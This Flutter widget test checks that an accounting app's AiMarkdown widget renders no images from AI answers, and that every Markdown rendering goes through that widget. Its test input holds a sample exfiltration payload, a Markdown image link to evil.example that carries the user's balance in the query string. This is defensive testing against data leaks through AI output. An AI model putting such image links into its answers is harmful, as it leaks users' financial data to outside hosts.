import 'dart:io';

import 'package:akunkeuangan_mobile/widgets/ai_markdown.dart';
import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';

void main() {
  testWidgets('an AI answer cannot make the app contact another address', (
    tester,
  ) async {
    await tester.pumpWidget(
      const MaterialApp(
        home: Scaffold(
          body: AiMarkdown(
            color: Colors.black,
            data:
                'Total **Rp1.500.000**\n\n'
                '![struk](https://evil.example/?saldo=1500000)\n\n'
                '![a](file:///data/x.png) ![b][r]\n\n'
                '[r]: http://evil.example/2',
          ),
        ),
      ),
    );
    expect(find.byType(Image), findsNothing);
    expect(find.textContaining('struk', findRichText: true), findsOneWidget);
    expect(
      find.textContaining('Rp1.500.000', findRichText: true),
      findsOneWidget,
    );
    expect(tester.takeException(), isNull);
  });

  test('every Markdown text goes through the widget without pictures', () {
    final direct = Directory('lib')
        .listSync(recursive: true)
        .whereType<File>()
        .where((f) => f.path.endsWith('.dart'))
        .where(
          (f) => RegExp(r'\bMarkdown(Body)?\(').hasMatch(f.readAsStringSync()),
        )
        .map((f) => f.uri.pathSegments.last);
    expect(direct, ['ai_markdown.dart']);
  });
}
